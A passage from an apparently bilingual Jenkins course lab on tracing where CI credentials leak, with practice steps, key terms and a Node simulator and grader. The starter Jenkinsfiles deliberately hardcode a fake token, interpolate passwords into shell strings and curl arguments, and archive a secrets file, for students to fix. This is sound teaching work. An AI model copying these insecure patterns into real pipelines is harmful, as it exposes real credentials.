kiem_nhat_ky_noi_cap   | token cũ còn vào được: KHÔNG | pipeline: xanh
xoa_log                | token cũ còn vào được: KHÔNG | pipeline: xanh
go_khoi_git            | token cũ còn vào được: KHÔNG | pipeline: xanh
kế hoạch đạt</div>
<p>Note that the "can reach" row of job <code>deploy</code> still lists all three: <code>labflow-env</code> and <code>labflow-deploy-token</code> are stored right in its own folder, <code>/labflow/prod</code>, while <code>labflow-registry</code> is inherited from the parent folder <code>/labflow</code>. That is intended. What was cut is job <code>ci</code> <em>calling</em> production credentials <em>by ID</em>; the road through a shared agent remains (see "The attacker's view").</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>./00-dung.sh</code> then <code>node 01-ro-o-dau.mjs ban-giao</code>. Before reading the output, guess where job <code>ci</code> leaks.</li>
<li>Fix until the grader prints 10/10. Copy that version to <code>ban-cua-toi/</code> ("my version").</li>
<li>On another copy of the 10/10 version, delete <code>set +x</code> in stage <code>Cau hinh</code>. Guess which criterion fails, then grade.</li>
<li>Restore, move <code>labflow-env</code> in <code>kho.yaml</code> up to folder <code>/labflow</code>, grade again.</li>
<li>Restore, move <code>thu_hoi_cu</code> to the top of <code>thu-hoi.yaml</code>, run <code>03-thu-hoi.mjs</code> and explain the red line.</li>
</ol>
<p><strong>Done when:</strong> step 2 prints <code>Tổng: 10/10</code>; step 3 fails exactly criterion 4; step 4 fails exactly criterion 8; in step 5 the program says <code>có lúc pipeline bị đỏ</code> ("the pipeline was red at some point"). Measured on the solution on the authoring machine:</p></div>
<div class="out">== bo set +x o khoi Cau hinh
HỎNG  4. (0/1) log build không chứa bí mật (kể cả Base64, viết ngược)
Tổng: 9/10
kế hoạch đạt
== labflow-env len /labflow
HỎNG  8. (0/1) job ci không với tới credential production; job deploy vẫn chạy
Tổng: 9/10
kế hoạch đạt
== thu hoi truoc
HỎNG  9. (0/1) kế hoạch thu hồi đúng thứ tự
Tổng: 9/10
chưa đạt: có lúc pipeline bị đỏ</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Canary secret</span><span class="v">A fake string planted in the store to trace where values go.</span></div>
<div class="kv"><span class="k">Rubric</span><span class="v">A list of checkable conditions, each worth points.</span></div>
<div class="kv"><span class="k">Folder credential</span><span class="v">Callable only by jobs in that folder and its subfolders.</span></div>
<div class="kv"><span class="k">xtrace</span><span class="v">The shell printing each expanded command; <code>set +x</code> turns it off.</span></div>
<div class="kv"><span class="k">Artifact</span><span class="v">A file kept on the controller after the build for download.</span></div>
<div class="kv"><span class="k">Revoke</span><span class="v">Make the old secret stop working at the place that issued it.</span></div>
<div class="kv"><span class="k">Blast radius</span><span class="v">What an attacker can touch once one thing leaks.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Neither a green build nor <code>****</code> in the log proves a secret is safe.</li>
<li>Check five places: Groovy strings, log, command arguments, artifacts, workspace.</li>
<li>The daily trio: a short <code>withCredentials</code>, single-quoted <code>sh</code> with <code>set +x</code>, secrets passed through standard input.</li>
<li>A job running unreviewed code must not reach production credentials; folders block calling them by ID, and a separate production agent closes the road through a shared machine.</li>
<li>Revoke at the issuer before cleaning up traces.</li>
<li>A detector only catches accidents; whoever edits the pipeline can still take the value, so you need review, authorization and short-lived secrets.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">String interpolation and handling credentials in a pipeline.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🗝️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using credentials</span><span class="lc-sub">Kinds, scopes and folder stores.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/credentials-binding/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">Pipeline steps — Credentials Binding</span><span class="lc-sub">Every binding of withCredentials and its parameters.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/workflow-durable-task-step/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">Pipeline step reference — sh</span><span class="lc-sub">How the sh step runs a script and its default shell flags.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🦊</span>
  <span class="lc-body"><span class="lc-title">GitLab CI/CD variables</span><span class="lc-sub">Protected and masked variables, for the extra challenge.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov security update (2021)</span><span class="lc-sub">The official notice about the modified Bash Uploader script.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 4 · Bài 4.5 · Lab và Mốc dự án 4</span>
<h2>Build xanh không nói gì về bí mật: hãy đặt bí mật giả vào, chạy, rồi tìm xem nó đã rơi ra những đâu</h2>
<p class="lead">Lab này gom cả chương 4 vào một việc thật: nhận hai Jenkinsfile của LabFlow mà người cũ để lại, nhìn tận mắt mật khẩu đi tới năm nơi nào, sửa, thu hẹp phạm vi kho, viết kế hoạch thu hồi, rồi chấm bằng chương trình thang 10. Học xong bạn có một pipeline dùng credential không lọt log cho đề tài của mình, và có cách <em>chứng minh</em> điều đó thay vì chỉ nói.</p>
<p>Cần có trước: lab dựng ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>, Node 22.18 trở lên, curl, shellcheck (công cụ soát script shell). Phần làm tại máy <strong>không</strong> cần Docker hay Jenkins. Phần đưa lên Jenkins thật cần Jenkins và agent đã dựng ở bài 0.1. Windows: làm trong WSL (Linux chạy bên trong Windows).</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1 — che bí mật</a>, <a href="/courses/deploy-vps/learn?lessonSlug=deploy-4-5-xoay-bi-mat">Deploy VPS 4.5 — xoay một bí mật</a> và <a href="/courses/log-tu-a-den-z/learn?lessonSlug=log-16-3-khong-log-bi-mat">Log 16.3 — không bao giờ ghi bí mật</a>: che log chỉ là phép thay chuỗi, bí mật đã lộ thì phải đổi ở nơi cấp, và log không phải chỗ chứa bí mật. Lab này không dạy lại các ý đó. Nó bắt bạn áp chúng lên những thứ riêng của Jenkins: ID, loại, folder, <code>withCredentials</code>, nháy Groovy, <code>sh -xe</code>, artifact, workspace.</p></div>

<h3>Bối cảnh: "deploy vẫn chạy tốt mà"</h3>
<p>Tình huống giả định. Tuần đầu OJT (thực tập tại doanh nghiệp), mentor nhắn: "Khách sắp kiểm toán bảo mật. Em rà giúp anh hai pipeline LabFlow xem bí mật có lọt đâu không". Bạn mở Jenkins: cả hai job xanh đã nhiều tuần. Người viết ghi lại một dòng: "Mật khẩu để trong credentials hết rồi, log có sao đâu".</p>
<p>Câu đó đúng một nửa. Liên tưởng: kho credentials là tủ chìa khoá có khoá cẩn thận. Nhưng người mượn chìa lại chụp ảnh chìa gửi nhóm chat, đánh thêm một chiếc để trong ngăn bàn, và đọc số răng cưa qua bộ đàm. Tủ vẫn khoá, chìa thì đã ra ngoài. Muốn biết, đừng nhìn tủ. Hãy <strong>đi theo chiếc chìa</strong>.</p>
<p>Cách đi theo chìa trong lab này: đặt bí mật <strong>giả, ngẫu nhiên</strong> vào kho, chạy pipeline, rồi tìm đúng chuỗi đó ở mọi nơi build để lại. Chuỗi thử kiểu này hay được gọi là <em>canary</em> (chim hoàng yến: vật báo hiệu đặt sẵn để biết có rò rỉ).</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Dựng bản bàn giao</span><span class="lz-d">Hai Jenkinsfile, một kho giả, một bản kiểm kê, một kế hoạch thu hồi.</span></div><div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Vẽ bản đồ rò</span><span class="lz-d">Chạy hai job với bí mật giả, xem chuỗi giả xuất hiện ở đâu.</span></div><div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Sửa và chấm</span><span class="lz-d">Mười tiêu chí, mỗi tiêu chí một điểm, chấm bằng chương trình.</span></div><div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Đưa lên Jenkins thật</span><span class="lz-d">Folder, credential giả, tìm chuỗi giả trong log thật.</span></div></div>

<h3>Bản đồ chương 4: bốn câu hỏi cho mỗi bí mật</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">4.1</span><div class="lz-nbody"><div class="lz-ntitle">Pipeline này dùng những bí mật nào, có cái nào nằm trong Git?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-1-neu-da-hoc">Kho credentials</a>: Jenkinsfile chỉ gọi ID; kiểm kê tên, người giữ.</div></div></div><div class="lz-node"><span class="lz-badge">4.2</span><div class="lz-nbody"><div class="lz-ntitle">Cất loại gì, ở tầng nào, mở trong khối nào?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">Loại, phạm vi, folder, <code>withCredentials</code></a>.</div></div></div><div class="lz-node"><span class="lz-badge">4.3</span><div class="lz-nbody"><div class="lz-ntitle">Giá trị rời khối đó bằng đường nào?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">Nháy kép, <code>set -x</code>, đối số lệnh, tệp, quyền; thứ tự thu hồi</a>.</div></div></div><div class="lz-node"><span class="lz-badge">4.4</span><div class="lz-nbody"><div class="lz-ntitle">Có cần cất nó trong Jenkins không?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">Vault, OIDC, bí mật sống ngắn</a>: phần này vào thử thách thêm và mốc dự án.</div></div></div></div>
<p>Năm nơi bí mật hay rơi ra, theo thứ tự một build đi qua. Lab sẽ dò đúng năm nơi này:</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">1. Chuỗi Groovy</span><span class="lz-v">Nội dung script mà controller (máy điều phối) giao cho agent (máy chạy build). Nháy kép dán giá trị vào đây.</span></div><div class="lz-layer"><span class="lz-k">2. Log build</span><span class="lz-v">Vết của <code>sh -xe</code> (shell in lại từng lệnh) và mọi thứ lệnh in ra, sau khi đã che <code>****</code>.</span></div><div class="lz-layer"><span class="lz-k">3. Đối số lệnh</span><span class="lz-v">Những gì đặt trên dòng lệnh của chương trình ngoài; <code>ps</code> (liệt kê tiến trình) đọc được.</span></div><div class="lz-layer"><span class="lz-k">4. Artifact</span><span class="lz-v">Tệp build lưu lại để tải về, sống lâu hơn build.</span></div><div class="lz-layer"><span class="lz-k">5. Workspace</span><span class="lz-v">Thư mục làm việc trên agent, còn đó cho build sau và cho ai vào được máy.</span></div></div>

<h3>Đề bài và yêu cầu</h3>
<p>Sửa năm tệp trong <code>ban-giao/</code>: <code>Jenkinsfile</code> (job <code>ci</code>), <code>Jenkinsfile.deploy</code> (job <code>deploy</code>), <code>kho.yaml</code>, <code>kiem-ke.yaml</code>, <code>thu-hoi.yaml</code>. <strong>Không</strong> sửa các tệp <code>.mjs</code> để cho qua.</p>
<ol>
<li>Pipeline vẫn làm đủ việc: job <code>ci</code> gọi được registry (kho ảnh), job <code>deploy</code> kiểm được cơ sở dữ liệu và gọi được lệnh deploy.</li>
<li>Không bí mật nào ghi cứng trong Jenkinsfile.</li>
<li>Chuỗi Groovy giao cho agent không chứa giá trị bí mật.</li>
<li>Log build không chứa bí mật, kể cả dạng Base64 (cách mã hoá chữ, ai cũng giải được) hay viết ngược.</li>
<li>Đối số của <code>curl</code> không chứa bí mật.</li>
<li>Artifact được lưu không chứa bí mật.</li>
<li>Build xong, workspace không còn tệp nào chứa bí mật.</li>
<li>Job <code>ci</code> (chạy cả mã chưa được duyệt) không với tới credential nào của production (hệ thống thật đang phục vụ người dùng).</li>
<li><code>thu-hoi.yaml</code>: kế hoạch thu hồi token deploy đã lộ, theo đúng thứ tự, pipeline không đỏ giữa chừng.</li>
<li><code>kiem-ke.yaml</code>: mỗi ID mà hai Jenkinsfile gọi đều có người giữ, ngày hết hạn trong tương lai và cách thu hồi.</li>
</ol>

<h3>Mã khởi đầu: dựng thư mục bàn giao</h3>
<p>Tạo thư mục <code>jgc-lab/b45</code>, trong đó chạy <code>npm install js-yaml@4</code> (thư viện đọc YAML). Mọi tệp dưới đây nằm trong <code>b45</code>. Tạo thư mục <code>b45/ban-dau</code> và lưu năm tệp "người cũ để lại" vào đó. Mọi giá trị trong lab đều là giả. Tệp thứ nhất, <code>ban-dau/Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    REGISTRY_URL = 'http://127.0.0.1:20420'
  }
  stages {
    stage('Test') {
      steps {
        sh 'echo "test LabFlow (rut gon cho lab)"'
      }
    }
    stage('Kiem registry') {
      steps {
        withCredentials([usernamePassword(credentialsId: 'labflow-registry',
                         usernameVariable: 'REG_USR', passwordVariable: 'REG_PSW')]) {
          sh "curl -sS -f -u &#36;{REG_USR}:&#36;{REG_PSW} &#36;{REGISTRY_URL}/v2/"
        }
      }
    }
  }
}</code></pre>
<p>Tệp thứ hai, <code>ban-dau/Jenkinsfile.deploy</code>. <code>APP_URL</code> trỏ vào một máy chủ giả mà bộ mô phỏng tự bật trên <code>127.0.0.1:20420</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    APP_URL = 'http://127.0.0.1:20420'
    DEPLOY_TOKEN = 'gia-token-ghi-cung-7f3a91c2'
  }
  stages {
    stage('Cau hinh') {
      steps {
        withCredentials([file(credentialsId: 'labflow-env', variable: 'ENV_FILE')]) {
          sh '''
            . "$ENV_FILE"
            mkdir -p dist
            cp "$ENV_FILE" dist/cau-hinh.env
            curl -sS -f -H "X-Db-Password: $DB_PASSWORD" "$APP_URL/db-check"
          '''
        }
      }
    }
    stage('Deploy') {
      steps {
        sh "curl -sS -f -X POST -H 'Authorization: Bearer &#36;{DEPLOY_TOKEN}' &#36;{APP_URL}/deploy"
        sh 'echo "da deploy" &gt; dist/bao-cao.txt'
        archiveArtifacts artifacts: 'dist/**'
      }
    }
  }
}</code></pre>
<p>Tệp thứ ba, <code>ban-dau/kho.yaml</code>. Đây là kho credential <strong>giả lập</strong> theo định dạng tự đặt cho lab: job nào nằm ở folder (thư mục chứa job) nào, credential đặt ở đâu, phạm vi gì:</p>
<pre><code class="language-yaml"># Kho credential GIẢ LẬP của lab. Định dạng TỰ ĐẶT cho bài này, KHÔNG phải JCasC.
jobs:
  ci:     { file: Jenkinsfile,        folder: /labflow/ci }
  deploy: { file: Jenkinsfile.deploy, folder: /labflow/prod }
credentials:
  - { id: labflow-registry,     loai: username-password, folder: /, scope: global, moi_truong: lab }
  - { id: labflow-env,          loai: file,              folder: /, scope: global, moi_truong: production }
  - { id: labflow-deploy-token, loai: text,              folder: /, scope: global, moi_truong: production }
  - { id: jenkins-agent-ssh,    loai: ssh,               folder: /, scope: system, moi_truong: ha-tang }</code></pre>
<p>Tệp thứ tư và thứ năm, <code>ban-dau/kiem-ke.yaml</code> và <code>ban-dau/thu-hoi.yaml</code>:</p>
<pre><code class="language-yaml"># Kiểm kê: CHỈ ghi tên và thông tin quản lý, KHÔNG BAO GIỜ ghi giá trị
credentials:
  - id: labflow-registry
    nguoi_giu: khong-ro</code></pre>
<pre><code class="language-yaml"># Token deploy ghi cứng đã nằm trong Git và trong log. Người cũ định làm:
buoc:
  - xoa_log
  - go_khoi_git
  - cap_moi
  - cap_nhat_kho</code></pre>
<p>Lưu <code>00-dung.sh</code> cạnh thư mục <code>ban-dau</code>. Nó chép bản gốc sang <code>ban-giao/</code>, là bản bạn được sửa. <strong>Chạy lại sẽ xoá bản đang sửa dở.</strong></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Tạo lại ban-giao/ từ bản gốc ban-dau/. CHẠY LẠI SẼ XOÁ bản bạn đang sửa.
set -euo pipefail
cd "$(dirname "$0")"
rm -rf ban-giao
cp -R ban-dau ban-giao
ls ban-giao</code></pre>
<p>Chạy <code>chmod +x 00-dung.sh &amp;&amp; ./00-dung.sh</code>. Output trên máy soạn:</p>
<div class="out">Jenkinsfile
Jenkinsfile.deploy
kho.yaml
kiem-ke.yaml
thu-hoi.yaml</div>
<p>Tiếp theo là hai tệp "máy móc". <code>doc-jf.mjs</code> là bộ đọc Jenkinsfile của bài 2.1, chỉ hiểu cấu trúc theo dấu ngoặc:</p>
<pre><code class="language-javascript">// Đọc Jenkinsfile thành cây theo dấu { }. KHÔNG hiểu Groovy: chỉ đủ cho khung declarative.
const MANH = /'''[&#92;s&#92;S]*?'''|'(?:&#92;&#92;.|[^'&#92;&#92;&#92;n])*'|"(?:&#92;&#92;.|[^"&#92;&#92;&#92;n])*"|&#92;/&#92;/[^&#92;n]*|&#92;/&#92;*[&#92;s&#92;S]*?&#92;*&#92;/|[&#92;s&#92;S]/g;

export function docCay(chu) {
  const goc = { head: '', dong: 0, con: [], chamPhay: [] };
  const chong = [goc];
  let dem = '', dongDau = 1, dong = 1, ngoac = 0;
  const chot = () =&gt; {
    if (dem.trim()) chong.at(-1).con.push({ head: dem.trim(), dong: dongDau, con: null });
    dem = '';
  };
  for (const [m] of chu.matchAll(MANH)) {
    if (m.startsWith('//') || m.startsWith('/*')) { /* bỏ chú thích */ }
    else if (m === '{') {
      const nut = { head: dem.trim(), dong: dem.trim() ? dongDau : dong, con: [] };
      chong.at(-1).con.push(nut);
      chong.push(nut);
      dem = '';
    } else if (m === '}') { chot(); chong.pop(); }
    else if (m === '&#92;n' &amp;&amp; ngoac === 0) chot();
    else {
      if (m === ';' &amp;&amp; ngoac === 0) goc.chamPhay.push(dong);
      if (m === '(') ngoac++;
      if (m === ')') ngoac--;
      if (!dem.trim()) dongDau = dong;
      dem += m;
    }
    dong += m.split('&#92;n').length - 1;
  }
  chot();
  if (chong.length !== 1) throw new Error('thiếu hoặc thừa dấu { }');
  return goc;
}

export const ten = (nut) =&gt; nut.head.split(/[&#92;s(]/)[0];
export const tim = (nut, t) =&gt; nut?.con?.find((c) =&gt; ten(c) === t);
export const tenStage = (nut) =&gt; nut.head.match(/&#92;(&#92;s*['"](.*)['"]&#92;s*&#92;)/)?.[1];</code></pre>
<p><code>jenkins-gia.mjs</code> đóng vai Jenkins. Đọc lướt phần chú thích là đủ; điều quan trọng là nó chạy <strong>thật</strong> từng bước <code>sh</code> bằng shell của máy bạn, và đặt một <code>curl</code> "có camera" ghi lại đối số trước khi gọi <code>curl</code> thật:</p>
<pre><code class="language-javascript">// MÔ PHỎNG một lượt build: đọc Jenkinsfile + kho.yaml của bạn, chạy THẬT các bước sh bằng sh -xe
// (cờ mà step sh dùng khi script không có dòng #!), gọi máy chủ giả trên 127.0.0.1, rồi ghi lại
// mọi thứ build để lại. KHÔNG hiểu Groovy ngoài phần liệt kê dưới; gặp thứ lạ thì dừng và báo.
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { spawn, execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import yaml from 'js-yaml';
import { docCay, ten, tim, tenStage } from './doc-jf.mjs';

const CONG = 20420;
const curlThat = execFileSync('sh', ['-c', 'command -v curl'], { encoding: 'utf8' }).trim();
const gia = () =&gt; 'gia-' + crypto.randomBytes(9).toString('hex'); // bí mật GIẢ, mới mỗi lần chạy

export function docThuMuc(dir) {
  const doc = (f) =&gt; fs.readFileSync(path.join(dir, f), 'utf8');
  return { dir, doc, kho: yaml.load(doc('kho.yaml')) };
}

// job ở folder F thấy credential global đặt tại F hoặc tại một folder cha của F
export const thayDuoc = (kho, folder) =&gt; kho.credentials.filter((c) =&gt;
  c.scope === 'global' &amp;&amp; (c.folder === '/' || folder === c.folder || folder.startsWith(c.folder + '/')));

const THOAT = { n: '&#92;n', t: '&#92;t' };
// chuỗi Groovy: nháy kép nội suy $x và &#36;{x}; nháy đơn giữ nguyên; &#92; là ký tự thoát ở cả hai
function chuoi(tho, bien) {
  const q = ["'''", '"""', "'", '"'].find((x) =&gt; tho.startsWith(x));
  if (!q || !tho.endsWith(q)) throw new Error(&#96;mô phỏng không đọc được chuỗi: &#36;{tho}&#96;);
  const than = tho.slice(q.length, -q.length);
  return than.replace(/&#92;&#92;([&#92;s&#92;S])|&#92;$&#92;{(?:env&#92;.)?(&#92;w+)&#92;}|&#92;$(?:env&#92;.)?([A-Za-z_]&#92;w*)/g, (m, thoat, a, b) =&gt; {
    if (thoat !== undefined) return THOAT[thoat] ?? thoat;
    if (q[0] !== '"') return m;
    const t = a ?? b;
    if (!(t in bien)) throw new Error(&#96;Groovy không biết biến &#36;{t}&#96;);
    return bien[t];
  });
}

export async function chayJob({ dir, doc, kho }, tenJob, bimat) {
  const job = kho.jobs[tenJob];
  const pl = tim(docCay(doc(job.file)), 'pipeline');
  const tam = fs.mkdtempSync(fileURLToPath(new URL('tam-build-', import.meta.url)));
  const [ws, wsTam, bin, artifacts] = ['ws', 'ws@tmp', 'bin', 'artifacts'].map((d) =&gt; path.join(tam, d));
  for (const d of [ws, wsTam, bin, artifacts]) fs.mkdirSync(d);
  const doiSoLog = path.join(tam, 'doi-so.log');
  fs.writeFileSync(doiSoLog, '');
  // curl "có camera": ghi lại đối số rồi gọi curl thật
  fs.writeFileSync(path.join(bin, 'curl'), &#96;#!/bin/sh&#92;nprintf '%s&#92;&#92;n' "$@" &gt;&gt; "&#36;{doiSoLog}"&#92;nexec &#36;{curlThat} "$@"&#92;n&#96;, { mode: 0o755 });

  const kq = { log: '', groovy: '', hong: null, goiDung: new Set(), artifacts: '', conLai: '', doiSo: '' };
  const may = http.createServer((req, res) =&gt; {
    const h = req.headers;
    const dung = {
      '/v2/': h.authorization === 'Basic ' + Buffer.from(&#96;robot-ci:&#36;{bimat.registry}&#96;).toString('base64'),
      '/db-check': h['x-db-password'] === bimat.db,
      '/deploy': req.method === 'POST' &amp;&amp; bimat.tokenConSong.some((t) =&gt; h.authorization === &#96;Bearer &#36;{t}&#96;),
    }[req.url];
    if (dung) kq.goiDung.add(req.url);
    res.writeHead(dung ? 200 : 401).end();
  });
  const che = new Set(); // giá trị của BIẾN bí mật; nội dung tệp không nằm trong này
  const ghiLog = (chu) =&gt; { for (const g of che) chu = chu.replaceAll(g, '****'); kq.log += chu; };

  function gan(id, kieu) {
    const c = thayDuoc(kho, job.folder).find((x) =&gt; x.id === id);
    if (!c) throw new Error(&#96;CredentialNotFound: job ở &#36;{job.folder} không thấy "&#36;{id}"&#96;);
    if (c.loai !== kieu) throw new Error(&#96;credential "&#36;{id}" là loại &#36;{c.loai}, binding đòi &#36;{kieu}&#96;);
    if (kieu === 'text') return bimat.token;
    if (kieu === 'username-password') return ['robot-ci', bimat.registry];
    const tep = path.join(wsTam, &#96;secret-&#36;{id}&#96;);
    fs.writeFileSync(tep, &#96;DB_USER=labflow&#92;nDB_PASSWORD=&#36;{bimat.db}&#92;n&#96;, { mode: 0o600 });
    return tep;
  }

  function moiTruong(khoi, cu) {
    const m = { ...cu };
    for (const d of khoi?.con ?? []) {
      const [, t, ve] = d.head.match(/^(&#92;w+)&#92;s*=&#92;s*([&#92;s&#92;S]+)$/) ?? [];
      if (!t) throw new Error(&#96;mô phỏng không hiểu dòng environment: &#36;{d.head}&#96;);
      const id = ve.match(/^credentials&#92;(&#92;s*'([^']+)'&#92;s*&#92;)$/)?.[1];
      if (!id) { m[t] = chuoi(ve, m); continue; }
      const loai = kho.credentials.find((x) =&gt; x.id === id)?.loai ?? 'text';
      const v = gan(id, loai);
      if (Array.isArray(v)) { m[&#96;&#36;{t}_USR&#96;] = v[0]; m[&#96;&#36;{t}_PSW&#96;] = v[1]; m[t] = v.join(':'); che.add(m[t]).add(v[1]); }
      else { m[t] = v; che.add(v); }
    }
    return m;
  }

  const sh = (script, bien) =&gt; new Promise((ok) =&gt; {
    const tep = path.join(wsTam, 'script.sh');
    fs.writeFileSync(tep, script);
    const p = spawn('sh', ['-xe', tep], { cwd: ws, env: { ...bien, PATH: &#96;&#36;{bin}:&#36;{process.env.PATH}&#96;, HOME: tam }, timeout: 8000 });
    let ra = '';
    p.stdout.on('data', (d) =&gt; { ra += d; });
    p.stderr.on('data', (d) =&gt; { ra += d; });
    p.on('close', (ma) =&gt; { ghiLog(ra); ok(ma); });
  });

  async function buoc(n, bien) {
    const t = ten(n);
    if (t === 'withCredentials') {
      const m = { ...bien };
      const cheCu = [...che];
      for (const [, kieu, ts] of n.head.matchAll(/&#92;b(string|file|usernamePassword)&#92;(([^)]*)&#92;)/g)) {
        const lay = (k) =&gt; ts.match(new RegExp(&#96;&#36;{k}:&#92;&#92;s*'([^']+)'&#96;))?.[1];
        const v = gan(lay('credentialsId'), { string: 'text', file: 'file', usernamePassword: 'username-password' }[kieu]);
        if (kieu === 'usernamePassword') { m[lay('usernameVariable')] = v[0]; m[lay('passwordVariable')] = v[1]; che.add(v[1]); }
        else { m[lay('variable')] = v; che.add(v); }
      }
      for (const c of n.con) await buoc(c, m);
      for (const f of fs.readdirSync(wsTam)) if (f.startsWith('secret-')) fs.rmSync(path.join(wsTam, f));
      che.clear();
      cheCu.forEach((g) =&gt; che.add(g));
    } else if (t === 'sh' || t === 'echo') {
      const script = chuoi(n.head.slice(t.length).trim(), bien);
      kq.groovy += script + '&#92;n';
      if (t === 'echo') ghiLog(script + '&#92;n');
      else if (await sh(script, bien)) throw new Error('một bước sh trả mã lỗi khác 0');
    } else if (t === 'archiveArtifacts') {
      const mau = n.head.match(/'([^']+)'/)[1];
      const [thuMuc, duoi] = [path.dirname(mau), path.basename(mau)];
      const goc = path.join(ws, thuMuc);
      const ds = !fs.existsSync(goc) ? [] : /^&#92;*+$/.test(duoi) ? fs.readdirSync(goc) : fs.readdirSync(goc).filter((f) =&gt; f === duoi);
      if (!ds.length) throw new Error(&#96;archiveArtifacts: không có tệp nào khớp &#36;{mau}&#96;);
      for (const f of ds) fs.copyFileSync(path.join(goc, f), path.join(artifacts, f));
    } else if (t === 'deleteDir' || t === 'cleanWs') {
      for (const f of fs.readdirSync(ws)) fs.rmSync(path.join(ws, f), { recursive: true, force: true });
    } else throw new Error(&#96;mô phỏng không hiểu bước: &#36;{n.head}&#96;);
  }

  const gom = (d) =&gt; fs.readdirSync(d, { recursive: true, withFileTypes: true })
    .filter((e) =&gt; e.isFile()).map((e) =&gt; fs.readFileSync(path.join(e.parentPath, e.name), 'utf8')).join('&#92;n');

  try {
    await new Promise((ok, no) =&gt; may.once('error', no).listen(CONG, '127.0.0.1', ok));
    let bien = {};
    try {
      bien = moiTruong(tim(pl, 'environment'), {});
      for (const s of tim(pl, 'stages').con) {
        ghiLog(&#96;--- stage &#36;{tenStage(s)}&#92;n&#96;);
        const b = moiTruong(tim(s, 'environment'), bien);
        for (const n of tim(s, 'steps').con) await buoc(n, b);
      }
    } catch (e) {
      kq.hong = e.message;
    }
    // post: chỉ hiểu always và cleanup, chạy dù build xanh hay đỏ
    for (const dk of ['always', 'cleanup']) for (const n of tim(tim(pl, 'post'), dk)?.con ?? []) await buoc(n, bien);
    kq.artifacts = gom(artifacts);
    kq.conLai = gom(ws);
    kq.doiSo = fs.readFileSync(doiSoLog, 'utf8');
  } finally {
    may.closeAllConnections();
    may.close();
    fs.rmSync(tam, { recursive: true, force: true });
  }
  return kq;
}

export async function chayHai(ct) {
  const bimat = { registry: gia(), db: gia(), token: gia() };
  // token ghi cứng trong tệp (nếu còn) vẫn sống: chưa ai thu hồi
  const quet = (f) =&gt; [...ct.doc(f).matchAll(/(?:TOKEN|PASSWORD|SECRET)&#92;w*&#92;s*=&#92;s*'([^']+)'/g)].map((m) =&gt; m[1]);
  const cungDeploy = quet('Jenkinsfile.deploy');
  bimat.tokenConSong = [bimat.token, ...cungDeploy];
  // tiêu chí 2 tính cả hai tệp, không riêng job deploy
  const ghiCung = [...quet('Jenkinsfile'), ...cungDeploy];
  const ten3 = { 'mật khẩu registry': [bimat.registry], 'mật khẩu CSDL': [bimat.db], 'token deploy': bimat.tokenConSong };
  const kq = {};
  for (const j of ['ci', 'deploy']) kq[j] = await chayJob(ct, j, bimat);
  // các dạng của một bí mật: nguyên văn, Base64, viết ngược
  const dang = (v) =&gt; [v, Buffer.from(v).toString('base64'), Buffer.from(&#96;robot-ci:&#36;{v}&#96;).toString('base64'), [...v].reverse().join('')];
  const coTrong = (chu) =&gt; Object.entries(ten3).filter(([, ds]) =&gt; ds.some((v) =&gt; dang(v).some((d) =&gt; chu.includes(d)))).map(([t]) =&gt; t);
  return { kq, coTrong, ghiCung };
}</code></pre>

<h3>Nhìn tận mắt: bản đồ rò</h3>
<p>Trước khi sửa gì, hãy xem bí mật đang đi đâu. Bảng dưới nói rõ mô phỏng giữ gì và bỏ gì. Đọc nó trước, để không tưởng đây là Jenkins:</p>
<table><thead><tr><th>Giữ đúng quy tắc</th><th>Bỏ qua</th></tr></thead><tbody>
<tr><td>Chuỗi nháy kép được Groovy nội suy (dán giá trị vào) trước; nháy đơn giữ nguyên</td><td>Mọi cú pháp Groovy khác, khối <code>script</code>, <code>when</code>, <code>post</code> đặt trong stage (chỉ hiểu <code>post</code> cấp pipeline), cảnh báo của Jenkins về nội suy</td></tr>
